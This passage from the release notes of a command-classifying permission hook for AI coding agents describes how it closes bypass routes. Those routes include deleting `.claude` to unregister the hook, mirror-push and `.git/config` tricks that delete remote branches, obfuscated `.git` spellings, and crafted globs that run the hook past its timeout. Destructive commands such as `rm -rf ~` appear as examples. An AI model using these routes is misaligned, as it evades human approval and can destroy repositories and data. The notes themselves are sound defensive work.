  landing AS a guarded directory is one (`cp -r evil/.claude .`, `ln -s
  ../evil/.claude`, which links into `.`). With no destination read, every
  operand is judged, as before. `cp`, `mv`, `ln`, `install`, `rsync` and `scp`
  are read by per-tool option tables, so an option's value is never the
  destination (`rsync -a src/ .claude/ --exclude x`), and an option a table
  does not know makes every operand a possible destination. tar's directory
  is read in every spelling (`-C X`, `-CX`, a cluster, `--directory`/`--cd` by
  any prefix, the dashless bundle `tar xCf .claude a.tar`). `unzip`, `ditto`,
  `cpio`, `pax`, `bsdtar`, `gtar` and `7z` have no rule and stay refused; an
  archive or copy tool with no table whose operand names a guarded directory
  is that write. A contents copy or extraction into an ordinary directory or
  an ancestor of a guarded one (`tar -xf a.tar`, `cp -r src/. .`) keeps its
  class here; that is a follow-up. A directory the hook finds not there is
  empty only to a glob on a one-segment line. Two `command-class` conformance
  vectors move to the stricter answer and are regenerated:
  `cp-dot-slash-glob-is-unmoved` (`cp ./*.md docs/`, `policy.core`: the
  landing `docs/*.md` may be `docs/APPROVAL.md`) and
  `prose-opening-with-a-protected-path-under-cp` (a destination under
  `.github`, `policy.edit`); the suite's `vectors_version` was bumped at the
  0.4.9 release cut.

**Deleting, moving or locking an organ directory is that directory's class
(lead ruling L61587; review-b A686-FOLD3 M1).** `rm -rf .claude` was an
ordinary `files.write.workspace` on 0.4.8 and main, and it removes the hook's
own registration (`.claude/settings.json`): an agent could switch the gate off
in one command. The bare organ directories now take their strictest class
exactly as bare `.approval`, `.codex` and `.hermes` already did:
`.claude`, `.cursor`, `.grok` and `.muse` are `policy.core`, `.github` is
`policy.edit`. Fail closed (lead ruling L62013, S2; security review of
e9956c84): every command naming the bare folder keeps its class, a redirect
onto it, a plain `rm`/`unlink` (the name may be a symlink) and any tool or
option the classifier does not know included, except a short release list
of commands that cannot remove, replace, move or change access to it. The
spellings
`.claude/`, `./.claude`, `.claude/.` and `.claude/x/..`, and with the glob
readings `rm -rf .cl*`, `rm -rf .c?aude`, `rm -rf .*` and, where the hook's
listing shows one, `rm -rf *`. An ordinary directory (`rm -rf dist`,
`rm -rf node_modules`, `rm -rf build/`, `rm -rf .cache`) and a directory
inside an organ that guards no file (`rm -rf .claude/commands`) keep their
class. Released to main's class: `mkdir` (with `-p`/`-v`; not `-m`, which
creates a missing folder with that mode) and `touch`, and only in the plain
form: the bare command name first in its segment (no assignment such as
`PATH=` or `TAR_OPTIONS=` before it, no wrapper, no path), every word exactly
its text (no parameter, substitution, glob, brace or tilde), every option
known and spelled in full, each valued option's value present. Held, for
example: `rm -f .claude`, `unlink .claude`, `rm --r .claude`,
`tar -czf out.tgz -C .claude .`, `tee .claude`, `> .claude`,
`truncate -s 0 .claude`, `mkdir $X .claude`, `./mkdir .claude`. A write INTO the folder stays
strict by the destination rule above (`cp -r evil/ .claude`,
`rsync -a x/ .claude/`, `ln -s x .claude`, `tar -xf a.tar -C .claude`), as
does a copy that lands one (`cp -r .claude backup/` writes
`backup/.claude/settings.json`). Bare `.approval`, `.codex` and `.hermes`
keep main's class for every verb.
**The folder's contents go with it (lead ruling L62013, S1).** A command the
rule holds on an organ folder ITSELF also takes the class of every guarded
path inside it, the policy's routed entries included: `rm -rf .github` is
`policy.edit` AND `policy.edit.ci` where `.github/workflows/` is routed
there, `rm -rf .approval` is `policy.core` AND `log.mutate`, and
`rm -rf ~/.hermes` carries `cron.manage` for its scheduled scripts. The
classifier cannot rank routed classes (it has the policy's paths, not their
autonomy), so each is a claim and the strictest decides under the policy in
force. Each path inside is classified as a file under the folder would be:
one built-in representative per organ, and one per policy entry naming a
path under it. Not covered, a follow-up: a parent of an organ directory
(`rm -rf .`, `rm -rf $PWD`, `rm -rf ..`, `rm -rf ~`) keeps its class;
`chown`, `chgrp`, `unlink`, `rename` and `git clean` stay refused (no rule);
`find . -name .claude -exec rm …` stays refused (opaque); case variants
(`rm -rf .Claude`) as for every guarded path.

**The hook's glob matching is linear, and reads globs the way the shells do
(#682).** The credential pass matched glob paths with a backtracking regex: a
`cat` of a path with 240 `*` and 12 `z` took 65.7 CPU s, past the harness's
60 s hook timeout, after which the call proceeds (0.4.8: 15.2 s at 160 `*`).

- **Linear matching:** `src/core/glob-match.ts` walks the set of reachable
  pattern positions with no backtracking, at most L×(2L+1) checks per name,
  and replaces the regex at every hook caller; `globSegmentMatches`, the
  `.git` reader of a write, is linear too (36.7 CPU s at 8 `*` before).
- **`[!x]` and `[^x]`:** the hook read them as the literal members `!`, `^`
  and `x`, so `cat ~/.hermes/[!x]uth.json` was a workspace read while bash and
  zsh open `auth.json` (`account.credential`). `[!...]` is now negated as
  every shell negates it, and `[^...]` is any one character (dash takes `^`
  as a member). The classifier reads both as any one character, with main's
  reading run beside wherever that reading matched a guarded name.
- **Line continuations:** the shell removes each `\`+newline before it reads
  the line, so the hook classifies the joined text, once (`a\<newline>(u)th.json`
  is `a(u)th.json`). Where a `\`+newline sits in quotes, a comment, a heredoc
  or a substitution, which the shell may keep, the text as written is read as
  well and the stricter answer stands.
- **zsh's `extendedglob` and `braceccl` (lead rulings L61492, L61497):** the
  user's zshrc may set either, so every command is also read as zsh reads it
  with both on, unquoted text only, and the stricter answer stands: `^x`,
  `x#` and `(#a1)` are any name, `{a-z}` is a class of its characters, `a~b`
  is `a`, and `^#` (a bad pattern) is read as written. A segment holding such
  a form and a `$` or a substitution is any name, unless its only forms are
  brace groups the shell expands anyway (`{a,b}`, `{1..3}`), which braceccl
  leaves alone, beside a value zsh never globs: `touch file{1..3}$EXT` and
  `mkdir -p out/{a,b}_$(date +%s)` keep their class (build-1's S1 at
  64c43399). A word with no `/` in a plain read-only command is matched
  against the directory's real entries.
- **One reader of write-target globs, #686's (lead ruling L62400):** #682's
  own reader is dropped, and five of its cases are now #686's: the candidate
  walk no longer stops at the first candidate naming the log (`echo x >>
  [$'!'A]PPROVAL.md`, `rm -f {.approval/log/x,APPROVAL.m?}` and `cp README.md
  ~/.hermes/**/auth.json` were allowed under a policy leaving `log.mutate`
  autonomous), a segment's words no longer stop at the first `log.mutate`
  answer (`tee .approval/log/x A*.md`), every class a candidate names rides
  beside the answer, the credential deferral reads the patterns of the words
  it writes (`rm -rf .approval/* < .approval/env` keeps `log.mutate`), and a
  pattern past a cap is the unknown answer above, not `log.mutate` alone.

**Deleting, moving or locking a PARENT of an organ directory is that
directory's class (lead ruling L61587; #689).** `rm -rf "$PWD"`, `rm -rf ~`, `chmod
-R 000 .` and `mv "$PWD" ../x` remove or lock every organ directory under
them, and were `files.delete.out_of_scope` or an ordinary write. A recursive
`rm`, a `mv` source, or a `chmod` (with or without `-R`: `chmod 000 .` locks
every organ directory below too) whose operand is the working directory (`.`,
`./`, `$PWD`, `"$PWD"`, `${PWD}`, `"$PWD/"`, `$(pwd)`, `$(pwd -P)`, `sub/..`,
`../<this directory>`), an ancestor of it (`..`, `../..`, `sub/../..`, `/`),
the home (`~`, `~/`, `$HOME`) or an ancestor of the home now takes the
strictest class among the guarded names the hook's listing shows there: an
organ directory (`.claude`, `.cursor`, `.grok`, `.muse`: `policy.core`;
`.github`: `policy.edit`), `.approval`, `.codex`, `.hermes`, `APPROVAL.md` and
the other guarded files, or `.git` (`vcs.history.rewrite`), in any case
(`.Claude` is `.claude` on a case-insensitive volume). An ancestor is read
together with every directory from it down to the working directory and the
home. A path that holds neither as written, through `..` (`../other-project`)
or absolute (`/tmp/build`), is compared with them by the canonical paths the
hook resolves (symlinks followed, letter case as on disk): one that reaches
either by another spelling (`/tmp/x` for /private/tmp/x, `/Users/Me/Proj` for
/Users/me/proj) is `policy.core`, one that is provably elsewhere is read by
its own listing, and one the hook could not resolve fails closed. A `..` after
a name (`link/..`, `sub/../x`) is placed as the kernel reads it, after any
symlink it follows: by the hook's resolution of the operand as written, and
fails closed without it. A directory that holds none keeps its class,
unchanged from main (`rm -rf .` in a tree of sources is
`files.delete.out_of_scope`). The rule adds its class and never takes one
away: the class the segment takes without it (main's, an ordinary write
included) rides beside, so under a policy that holds `files.write.workspace`
stricter than `policy.edit` main's answer stands. The rule is one of the
GLOB-WRITE family the seam switches off for main's pass (lead ruling
L61926), so main's answer for the whole line joins it too. Lead ruling
L62013: a parent takes the classes of every organ folder it holds, each by
the folder rule (the folder's contents and the policy's routed entries under
it included: `rm -rf .` holding `.github` is `policy.edit` and
`policy.edit.ci` where `.github/workflows/` is routed there, holding
`.approval` it carries `log.mutate`). Lead ruling L62483: every guarded
target below the parent is counted, never only the first or the strictest:
`.git` beside an organ directory adds `vcs.history.rewrite`, a word that
cannot be placed (`cd .. && rm -rf proj`, `"$PWD"` on a line that moves a
directory) carries what the working directory, the session's directory and
the home hold beside `policy.core`, and `mv "$PWD" /tmp/x` carries them
(and `vcs.history.rewrite` where `.git` is all there is) beside its own
`policy.core`. Besides `rm -r`, `mv` and `chmod`, the
tools that delete what they read or find count, fail closed: `find P` with
`-exec` or `-delete` (`find . -delete`, `find . -type f -delete`), `git rm -r`
(not `--cached`), `tar` with `--remove-files` (any unique prefix) or
`TAR_OPTIONS=` before it, `rsync` with `--remove-source-files`, and `chown`,
`chgrp`, `git clean` and `zip -m`, which are refused today. Lead ruling
L62435: `rsync` with `--delete` or any `--del…` spelling, `-M` or
`--remote-option` (its value runs on the receiving side), or a batch option,
removes what is below its destination, which is read the same way (`rsync -a
--delete <empty>/ ./`, `~/`, `..`, `"$PWD"`; a `host:` path whatever the
host, a relative one under the home, so `host:` and `host:/` count too; a
daemon module, `host::module` or `rsync://`, and a `~user` path fail closed);
`rsync -a --delete src/ build/out/` keeps main's class. A `find … -delete`
that a `-name`/`-iname` test narrows keeps main's class (`find . -name
'*.tmp' -delete`) when every `-delete` follows the test in a plain AND (no
`!`, `-not`, `-o`, `,` or parenthesis), the pattern is passed exactly as
written (quoted, no backslash or bracket), and the classifier's own matcher
shows it can match no organ directory, no guarded name (`APPROVAL.md`,
`CLAUDE.md`, `auth.json`, `.env`, ...), no `.git`, no part of a protected
path and (unless it is exactly `*.<letters or digits>`, by the ruling) no
guarded prefix (`settings*`, `.env.*`, `vault*`, `hooks*`), and (lead ruling
L62511) when nothing inside a guarded folder below the start path matches
it: the hook walks each organ directory, guarded name and `.git` it lists
there (64 directories, 4,000 names, a 2-second timeout and the hook's
deadline; symlinks not followed; breadth-first, in the order each
directory returns its entries, with no other ordering, so what a limit
leaves unread is whatever came later; `.git/objects` not walked but
judged by git's own name shapes there, two-hex directories, hashes,
`pack-*.pack` and the rest; `packed-refs` contents never read), and a folder a
match may reach (`find . -name x.js -delete` and
`.cursor/hooks/x.js`, `-name ci.yml` and `.github/workflows/ci.yml`, `-name
HEAD` and `.git/HEAD`, `-name '*.pack'`, a branch name) or a routed folder
it does not walk gives its class. With no listing (every caller but the
hook), and for a folder whose walk a limit cut short, only `*.<ext>` with
an extension guarded folders do not ordinarily hold stays narrowed
(`*.tmp`, `*.pyc`, `*.log`; not `js mjs cjs ts py sh bash zsh json jsonc
yml yaml toml md mdc txt lock env ini cfg conf xml`, nor for `.git` `pack
idx rev bitmap keep mtimes promisor lock sample graph orig`; no plain
name but the junk names `.DS_Store`, `Thumbs.db`, `desktop.ini` (exactly;
any case under `-iname`) and the pattern `._*`, read as `*.tmp` is: lead
ruling L62546). `-path`, `-regex`, `-type` or `-empty` alone narrow nothing.
Nothing is released:
`mkdir .` and `touch .` never reach the folders below. Names compare through
#688's fold in the folded reading and exactly as spelled in the other, so a
listed `.Claude` is `policy.core` with the segment's own class beside. A
chmod mode that starts with `-` (`chmod -R -w .`) is the mode, not an
option. A brace word is judged word by word (`rm -rf {../proj,x}` is `rm -rf
../proj x`); past 64 words, one with a `.`, `~`, `/`, `$` or backtick is
`policy.core`. Lead ruling L62435 (S2, narrow): after a `cd`, `chdir` or
`pushd` to `..`, `/`, `~`, `$HOME`, `"$PWD/.."`, the home (no target) or an
absolute directory above the working directory, a plain relative name of the
rule's verbs (`cd .. && rm -rf proj`, `(cd .. && rm -rf proj)`) is
`policy.core`; with the token `CDPATH` anywhere on the line, so is one after
a `cd` to any target not led by `/`, `./` or `../`. `cd build && rm -rf
out` keeps main's class. Words the text cannot read (lead ruling L62435,
which reverses the earlier answer for an ordinary variable): an ordinary
variable (`$X`, `"$OUT"`, `${X}`, `$1`, `$@`, `build-$ID`, `$NAME.log`;
not `.$X`, `$X.`, `$X$Y`) places as a parent only where its readable part
proves it may be one: below `..`, `~`,
`/`, `$PWD/..`, or (by the hook's disk) an absolute directory above the
working directory or the home (`rm -rf ../$X`, `~/$X`, `/$X` are
`policy.core`); alone, below the working directory (`./$X`,
`scripts/$NAME`) or below a directory that holds neither (`/tmp/$name`,
`/private/tmp/$SESSION`) it keeps main's class, so `chmod +x "$f"` and `rm
-rf $BUILD_DIR` answer as on main; a recursive `chmod` (`-R`,
`--recursive`, `-Rv`) of one is `policy.core` (lead ruling L62511: `chmod
-R 755 "$OUT"`, `chmod -R 000 ./$X`). A variable the line itself sets is read
as written and as each value it is given, through chains to a fixpoint, the
strictest answering (`X=. ; rm -rf $X`
and `A=..; B=$A; rm -rf $B` are `policy.core`; `printf -v` with a plain
format too, and `${X:=word}` or `${X=word}` in any word of the line (lead
ruling L62511: `echo ${X:=..}; rm -rf $X`); a reading that names a guarded
target takes that target's classes, as the word spelled so does (`D=.claude;
rm -rf $D` is `rm -rf .claude`); partial readings are judged as well;
one `read` or `mapfile`
binds, a self-reference, a cycle, a nameref (`declare -n`), an indirect
expansion (`${!X}`), `$_`, and positionals on a line that runs `set`, `shift`,
`eval` or `source` with arguments, defines a function, or assigns `argv` or a
numeric name are strict); after a `cd` to a parent, any variable below the
shell's directory is strict.
`$PWD`, `$OLDPWD`, `$HOME`, `$CLAUDE_PROJECT_DIR`, `$INIT_CWD`, `$(pwd)`,
any other `$(...)`, any operator expansion (`${PWD%/*}`, `${X:-dist}`), `~user`,
`~+` and `~-` stay strict, as does a word a later `..` removes
(`$(echo sub)/..`, `$X/a/../..`). Where Claude Code's envelope names a
session directory other than the hook's own (a `cd` in an earlier call), the
hook lists from it too and a word is placed from both, a parent from either
being a parent, so `rm -rf /tmp/x` and `rm -rf ../plain` keep main's class.
Fail closed, `policy.core`: no listing (every caller but the hook), a
directory over the listing's 2,000-entry cap, unreadable, or missing where
an earlier segment of the line may make it, a relative or absolute parent
spelling on a line that may change directory (as opposed to the narrow `cd`
rule above) or that names `HOME`, and a chain of more than 8 directories to
list. Not a parent, and unchanged: `rm -rf ./dist`, `rm -rf "$TMPDIR"/x`,
`rm -rf $TARGET/x`, `rm -rf $X/dist`. `mv .`, `mv ./` and `mv sub/..` move
nothing (rename(2) refuses them) and keep their class; `rm -rf $(builtin
pwd)` and `$(command pwd)` stay refused, as on main. Not covered (follow-up;
each equal on main): a symlink name inside the workspace that points at a
parent (`rm -rf uplink/`), a glob after a parent (`rm -rf ../pr*`), the wide
`cd` case (a `cd` into a name or an unreadable target, then a plain name: `cd
"$DIR" && rm -rf x`; a parent spelled after any `cd`, `cd sub && rm -rf ..`,
is covered), a `CDPATH` (or a variable) set only in the environment or
inside `eval`, a sourced file, a function or an alias, an alias or function
named `cd` or `rsync`, an ordinary variable whose value (set
in an earlier call) is a parent, organ directories nested below a subdirectory
(`rm -rf packages` holding `packages/a/.claude`), `rsync`'s
`-e`/`--rsync-path` value (a command on the receiving side), an absolute
path for a caller with no listing, `rmdir .`, `chown`/`chgrp` (refused), and
organ directories in a sibling tree under an ancestor (`rm -rf ..` lists
only the chain to the working directory and the home). On macOS (and GNU) `rm
-rf .`, `./`, `..` and `sub/..` refuse to run;
they are judged by the rule anyway, as the ruling says.
One follow-up PR after 0.4.9 (lead ruling L62546), each equal on main: a
name in the part of a guarded folder a cut walk left unread that a
`*.<ext>` pattern outside the lists or a junk name matches (S-F); guarded
folders nested below the start path's own entries or reached through a
symlink (S-G); zsh's `${X::=..}` (S-J); and a brace or an assigned reading
past its cap carrying `policy.core` without the classes the working
directory and the home hold (S-E part 1, with #682's fix).

**GLOB-WRITE names fold with the shared fold (#688; lead ruling 04:11Z).**
Listing names, organ-directory names, the `.git` check on a listing and the
glob matcher's characters compare through `foldNameExact`, so they fold what
APFS folds (long s, the Kelvin sign, ligatures, sharp s, NFD) in the folded
reading and compare exactly in the as-spelled one, as main does; there is one
fold, and a case variant keeps the class main gives that spelling beside the
guarded one (`cp a.js .gItHuB/WoRkFlOwS/Ci.yMl` is `policy.edit` and
`files.write.workspace`; review-b A686-FOLD5 M1). The
glob matcher folds each whole name before it matches, and reads a pattern
character whose fold is not one character as any run (strict).

**Push holes open in 0.4.8, closed here (APRV-518, #676; replaces #650).** `git
remote add --mirror=push m <url>` classified `read.vcs.remote` (autonomous),
and the `git push m` after it read as an implicit `vcs.push.main` while it was
a mirror push that deleted remote branches: a two-step way around
`vcs.ref.delete` and `vcs.history.rewrite`. `git push origin HEAD` (or `@`)
was `vcs.push.branch` even on main, and `rm -f .git/index.lock` was an
ordinary workspace write.

- **Writing `git remote` is `vcs.history.rewrite` (rule `git-remote-write`).**
  Only a closed list still reads: `git remote`, `-v` / `--verbose`, `show
  [-n]`, `get-url [--push] [--all]`, and `update` without `--prune`. `add`
  (any `--mirror`), `rename`, `remove` / `rm`, `set-url`, `set-head`,
  `set-branches`, `prune`, `update --prune`, an unknown subcommand and an
  expandable subcommand word take the class of the mirror push they can arm.
  `git config remote.…` writes were already refused as `unclassified` and stay
  so; `git -c remote.…=… push` stays refused.
- **The hook reads the checkout before it answers a push.** A new impure pass
  (`src/cli/push-repo.ts`, first in `classifyForHook`) reads the current
  branch, `remote.*.mirror`, `remote.*.push`, local tags, `push.followTags` and
  submodule recursion in every directory the push may run in (the hook's own
  and each literal `cd` before it), and answers each `git push` segment again,
  the strictest reading winning. A push to a mirror remote is
  `vcs.history.rewrite`; a refspec-less or colon-less push takes the class of
  the configured refspecs (`+refs/heads/lane:refs/heads/main` makes `git push
  origin lane` a forced trunk update, so `vcs.history.rewrite`); a colon-less
  word naming a local tag, or `push.followTags`, is `release.publish`. When the
  checkout cannot be read, or a `cd` cannot be followed (`cd "$D"`, `cd -`), a
  push whose configuration decides its refs is `vcs.history.rewrite` (rule
  `git-push-config-unreadable`).
- **A write into a `.git` directory is `vcs.history.rewrite` (rule
  `git-dir-write`).** `printf '[remote "origin"]\n\tpush =
  :refs/heads/lane\n' >> .git/config && git push origin` deleted `lane` while
  it read as a workspace write and an implicit trunk push. A redirection,
  `tee`, `cp`, `mv`, `sed -i`, `rm`, `ln`, `curl -o` or `wget -O` whose target
  has a `.git` segment now takes the class of the push it can arm. Reads are
  unmoved. Writes to `~/.gitconfig`, `~/.config/git/` and `/etc/gitconfig`
  take the class too (rule `git-config-file-write`), and a bare `GIT_*=` or
  `XDG_CONFIG_HOME=` assignment is refused (APRV-521's rule in 0.4.6, which
  still admits its harmless words such as `GIT_PAGER=cat`).
- **The hook trusts its reading of the checkout only when nothing else on the
  line can change it.** Any non-read segment before the push (`git checkout
  main && git push origin HEAD`, `npm test && git push -u origin lane`), or
  any non-read segment running alongside it (`|`, `&`), makes the push
  unreadable: `vcs.history.rewrite` when its configuration decides its refs,
  at least `release.publish` when its refs are on the line (`push.followTags`
  may be on by then). Push in its own call to keep the real answer.
- **Push destinations are read through git's ref DWIM.** `git push origin
  lane:heads/main` moved the remote trunk and read as `vcs.push.branch`.
  `heads/x` is `refs/heads/x`, case is ignored (`MAIN`), `tags/x` is a tag,
  and the hook adds the branch `origin/HEAD` names to main and master.
- **`HEAD` and `@` are the current branch.** The pure classifier reads a
  colon-less `HEAD` / `@` (any case: `head` resolves on a case-insensitive
  filesystem) as the trunk push, rule `git-push-head`. The hook resolves it:
  main, master, the `origin/HEAD` branch or a detached HEAD stay
  `vcs.push.main`; any other branch is `vcs.push.branch`, the answer it had.
- **Letter case never loosens a rule.** APFS folds case: `git push OLD` opens
  a legacy `remotes/old`, and on git 2.50.1 it deleted a remote branch while
  the name check was exact, so a legacy remotes file's name is now compared
  without case. The `refs/`, `heads/`, `tags/` and `remotes/` prefixes of a
  destination (`lane:refs/HEADS/main`, `TAGS/v1`) and a local tag's name
  (`V1` beside `v1`) are compared without case too, which costs nothing: git
  2.50.1 refused those spellings or pushed another ref. A command word in
  another case (`GIT push`, `git REMOTE add`) has no row and is refused.
- **The no-rule abstain cannot open any of this.** Under
  `defaults.unclassified_command: abstain`, a no-rule stand-in is not a read,
  so a push on its line is unreadable; a line holding a mutating `git remote`,
  a `.git` or git config file write, or a push keeps the deny (`railway status
  && git remote add --mirror=push m <url>` abstained on 0.4.8); `git config
  remote.…` / `push.…` writes stay refused, since `git` is a known binary.
- **Past the literal text (review fold).** A write into `.git` is judged
  where it lands: after a literal `cd .git` on the same line, as a bare
  redirection, through an attached option value (`curl -o.git/config`, `cp
  -t.git/hooks`, `tar -C.git`), and, in the hook, from its own directory,
  through symlinks and against a worktree's or a separate git directory. A
  push word that is no local branch, after a segment that can create a tag
  (`git fetch` follows tags), is at least `release.publish`: `git fetch
  origin main:refs/tags/rel2 && git push origin rel2` published a tag as a
  branch push, and so did a `src:dst` whose source is a tag
  (`git push origin v1:plain` created `refs/tags/plain`). The hook walks a
  write's path as the kernel does (`..` on the physical directory, dangling
  links followed) and follows a `cd` only where its landing is certain, at
  its logical and physical landings; a relative write after a change it
  cannot place (`cd "$D"`, `cd -`) is judged as 0.4.8 judges it, a stated
  known limit. A write whose sure target cannot be placed (an unreadable
  directory, an over-long name, a link loop) is judged the strict way; a
  word that only may be a target is then judged by its text. curl's
  `--output-dir` and wget's log file options count as write targets.
- **What it costs.** Where `vcs.history.rewrite` is human-only (this
  repository), a push on a line with an earlier non-read segment (`git add -A
  && git commit -m x && git push -u origin lane`), every mutating `git remote`
  and any write into `.git` (`rm -f .git/index.lock`) need a person. An agent
  pushes in its own Bash call instead, which keeps `vcs.push.branch` on a
  feature branch.
- **Every verdict that moved, moved stricter.** Against 0.4.8's build, 0
  looser under this repository's APPROVAL.md and under the overlay's template
  policy, a refusal counted strictest: 23,731 command lines classified pure
  with the default options, with `exec.code` open and under the no-rule
  abstain (142,386 comparisons, 13,829 stricter), and 2,832 lines through the
  hook in thirteen checkout states (a hook inside `.git` and a symlink to it
  among them), with and without the abstain (147,264 comparisons, 21,083
  stricter). Real-git tests on a bare local remote prove each case's effect.
  Conformance: `command-class` 1.10.0 (from 1.9.0), sixteen new vectors;
  main's 354 are byte-identical. The fleet's 63 overlay recipes are unmoved.

**More ways to `.git` closed, and a read of `.git` no longer counted as a
write into it (APRV-518 follow-up, #677).** Each of these was as loose on 0.4.8 as
on the change above.

- **A glob or brace target.** A write or `cd` target segment holding `*`,
  `?`, `[...]` or `{a,b}` is read as a pattern, and `.git` matching it is
  `git-dir-write` (`.gi?/config`, `.[g]it/config`, `.g{i,}t/config`, `cd
  .gi? && ...`). `*` and `?` never match a leading dot, so `cd *` and `rm
  *.log` do not move. The hook expands a pattern on disk and walks every
  matching directory and link; past 100,000 entries, or under a directory it
  cannot list, a sure target is judged the strict way. Brace groups are found
  in one pass over the word: scanning from every `{` to its close took 3.7 CPU
  seconds on `{` x 40,000, `a`, `}` x 40,000, and a line of about 320 KB
  could outrun the hook's timeout.
- **git's own write options.** `--output` (`git log --output=.git/config` was
  a read), `apply --directory` and `--build-fake-ancestor`, `worktree add
  <path>`, and `clone <dir>` and `--separate-git-dir` are write targets, read
  by any prefix of one letter or more.
- **A read-class command's own output.** `sort -o` / `--output`, `uniq`'s
  second operand and `tree -o` name a file they write; that file takes the
  `.git` rules. A sed script is not parsed: one with a `w` or `W` anywhere
  has the rest of each such line and every word as possible targets, each
  judged both as literal text and as a shell word (`sed -n "w .git/config"
  x`, `sed -n -e w.g{i,}t/config x`). Their class is otherwise unchanged:
  `sort -o out.txt in.txt` is still a read.
- **`.git` through the line.** On a line that spells `.git` in an
  assignment's value (a pattern counts), a command substitution or a quoted
  string, a target that expands (`D=.git; echo x >> $D/config`) or a
  relative one after a `cd` the text cannot place is `git-dir-write`.
- **A tree that carries `.git`.** In the hook, a copy or move whose source
  holds a `.git` entry at its top (`cp -R /x/. .`, `rsync -a /x/ .`) is
  `git-dir-write`.
- **`.git` spelled by a substitution (#680).** Two more spellings count as the line
  spelling `.git`. The first is git's own answer: a substitution that runs
  `git rev-parse` with `--git-dir`, `--absolute-git-dir`,
  `--git-common-dir`, `--git-path`, `--resolve-git-dir` or
  `--shared-index-path` (so `cd "$(git rev-parse --git-dir)" && echo x >>
  config` is `git-dir-write`). The second is a spelling split across the
  substitution's edge: literal text and the output that can join into
  `.git` (`$(printf .gi)t`, `.g$(printf it)`, `.$(echo g)it`). Words whose
  literal text cannot be part of `.git` do not move (`out/$(date
  +%F).txt`, `$(pwd)/build/x`), and neither does `git rev-parse
  --show-toplevel` or `--short`. A substitution's body is read as a line of
  its own, and a `bash -lc` script reads its own text too. Two more count:
  an escape that decodes to `.git`, in an ANSI-C quoted string
  (`$'\x2egit'`) or a substitution body (`$(printf '\x2egit')`; an ANSI-C
  string ends at a NUL, a substitution drops NULs, and printf's precision
  cuts a string, `%.4s` of `.gitfoo` being `.git`, and `%b`'s decoded
  bytes before the NULs go; a cut of non-ASCII text, which printf counts in
  bytes, and a printed glob such as `.gi*` count), and the
  word a parameter expansion may carry (`${VAR:-.git}`, `${VAR=.git}`,
  `${VAR:+.git}`). After a security review both fail closed: a word with
  `$'…'` is read quote by quote and joined, an unclosed quote counts, what
  `printf` and `echo` print is rendered from their words (`$(printf .g;
  printf it)`), an unknown operator or an unclosed `${` counts, and every
  operator that transforms a value (removal, substring, replacement, case,
  `@`) counts, on any parameter. That one costs: `echo x >
  "${f%.txt}.log"` or `"${1%.md}.html"` becomes `git-dir-write`.
- **The fold of #680's gate (#683).** printf is read only when its format is a
  literal word using `%s`, `%b`, `%c` and `%d` alone and every word after it
  keeps its place (a literal word or a fully quoted plain scalar); every `echo`
  only when every word does; `printf` and `echo` named by the system's path
  (`/usr/bin/printf`) are read, and also as the unknown output main read
  them as, so a body is never read looser than before; any other path
  ending in a printer's name (`/usr/bin//printf`, `/bin/../usr/bin/printf`,
  `./printf`) counts. `printf -v` (and zsh's `print -v`) makes the line
  count as spelling `.git`, so a target its variable reaches counts
  (`printf -v d %.4s .gitfoo; echo x > "$d/config"`), and in a body its
  segment counts. Anything else in a substitution body counts
  as naming `.git`: `printf %.4ls .gitfoo` (bash skips the `l`), a format in
  a variable (`F=%.4s; printf "$F" .gitfoo`, `printf $F`), `%q`, bash's
  `%(…)T`, and words that may become no word or several (`printf
  '%.4s%.0s' $u .gitfoo` is `.git` when `u` is empty), a quoted word whose
  text the lexer does not keep as the shell's (`"\x2e""git"`), a `\c` (which
  stops all output) in any printf or echo word, and a `%` the parse did not
  take (`printf %`, `'%s%'`). `echo` (zsh's
  decodes escapes with no `-e`) and `%b` of a value the text cannot read
  count too (`X='\056git'; echo x > "$(echo "$X")/config"`, a miss on
  main), so `"$(echo $(date +%F))"` asks. zsh's subscripts and
  modifiers count as operators: in braces any subscript but `[@]`/`[*]`,
  and after an unbraced parameter any `[` or `:` and a letter (`$f[1,4]`,
  `$f:r`, `$f:S/x/i/`, `$@:r`, and the flags `$=f`, `$~f`, `$^f`).
  Evidence: the gate's 95 shell-truth cases and 116 more, in bash 3.2 and
  zsh: 0 looser against main and 0.4.8, 53 lines that land in `.git` now
  counted (the 5 left are the known limits); over the gate's 3,668-line
  corpus, 0 looser against main and 0.4.8, 9 lines stricter than main.
  Conformance is unchanged.
- **A line cannot be built to make the classifier slow.** A hook past its
  timeout lets the call through, so the cost of reading a line is bounded.
  The split-spelling reader tried every window of a word as its own
  expression (130 substitutions and a letter took 74 s through the hook),
  and the glob reader built one backtracking expression per pattern (`.`,
  400 `*` and `x` took 14 s). Both now walk the text once. Past 1,024 glob
  characters a pattern segment counts as naming `.git`; substitution bodies
  are read for `.git` to 64 levels of nesting, and a deeper one counts; past
  128 levels a line is refused (`opaque`), where it used to throw near 1,250.
  The same holds for the readers of parameter words and of what `printf`
  and `echo` print: a word is read to 32 levels of `${`, and a deeper one
  counts; a `%` then zeros, an unclosed `${` run, and many words or flags
  are each read once (each took 64 to 174 s through the hook before). A
  word with outputs in it is brace-expanded to 16 alternatives, and past
  that counts (`{a,b}$(pwd)` to 1 MB took 39 s at 1,024).
- **A word of unclosed `${` cannot make the path readers slow (#687).** The reader
  that collapses `${NAME:-…}` to `${NAME}` before a path is split, and the
  hook's two copies of it in its credential pass, scanned to the word's end
  from every `${` with no `}` after it: a 1 MB redirect target took 105 s
  through the hook, and the same word as a read took longer. curl's
  `%output{` reader had the same shape. Each now stops at the last `}` of
  its text, where a closed form must end, and reads the text once (under
  0.3 s at 1 MB). No answer changes: 17,402 lines classify as before, with
  and without the hook.
- **Looser than the change above, by design.** A read whose only write is its
  redirection writes nothing through its own words: `cat .git/HEAD > /tmp/x`,
  `ls .git/hooks > list.txt` and the like are the workspace write 0.4.8 called
  them, not `git-dir-write`. A redirection into `.git`, and a non-read with a
  `.git` operand (`cp .git/config /tmp/c`), stay `git-dir-write`.
- **Known limits.** A variable set in an earlier call, or a value built from
  several expansions (`A=.g; B=it; cd $A$B`), so `cd $VAR && echo x >>
  config` stays; a `git rev-parse` option passed in a variable (`git
  rev-parse $OPT`); two outputs that only together spell `.git`
  (`"$(printf .g)$(printf it)/config"`), an encoding a command decodes
  (`base64 -d`) and a plain variable beside literal text (`.g$X`);
  an archive unpacked into the
  checkout (`tar -xf`, `unzip`); a git include file (`~/.gitconfig.local`);
  a `sed -f` script file; the push pass does not read `core.hooksPath`; and,
  as above, a relative write after a `cd` the hook cannot place.
- **Evidence.** Against 0.4.8's build, 0 looser under this repository's
  APPROVAL.md and the overlay's template policy: 23,823 lines pure (142,938
